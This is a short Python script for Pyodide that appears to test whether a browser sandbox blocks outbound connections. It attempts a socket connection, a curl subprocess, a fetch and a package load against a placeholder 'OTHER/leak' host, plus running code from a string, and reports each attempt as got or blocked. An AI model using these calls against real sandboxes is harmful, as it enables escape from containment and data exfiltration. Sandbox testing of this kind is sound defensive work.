# Ways of Python itself to another host.
import asyncio
import js
from pyodide.ffi import to_js


async def attempt(name, work):
    try:
        found = work()
        if hasattr(found, "then") or hasattr(found, "__await__"):
            found = await asyncio.wait_for(asyncio.ensure_future(found), 1)
        print(f"GOT {name}: {found}" if found is not None else f"blocked {name}")
    except BaseException:
        print(f"blocked {name}")


def options(**more):
    return to_js(more, dict_converter=js.Object.fromEntries)


def socket():
    import socket

    line = socket.create_connection(("127.0.0.1", PORT), timeout=1)
    line.sendall(b"GET /leak?socket HTTP/1.0\r\n\r\n")
    return line.recv(10)


def package():
    import pyodide_js

    return pyodide_js.loadPackage("OTHER/leak-1.0-py3-none-any.whl")


def command():
    import subprocess

    return subprocess.run(["curl", "OTHER/leak?curl"], capture_output=True).stdout


async def main():
    await attempt("a socket", socket)
    await attempt("a command", command)
    await attempt("fetch", lambda: js.fetch("OTHER/leak?fetch", options(mode="no-cors")))
    await attempt("code from a text", lambda: js.Function.new("return 1")())
    try:
        await asyncio.wait_for(package(), 1)
    except BaseException:
        pass
    print("DONE")


asyncio.run(main())
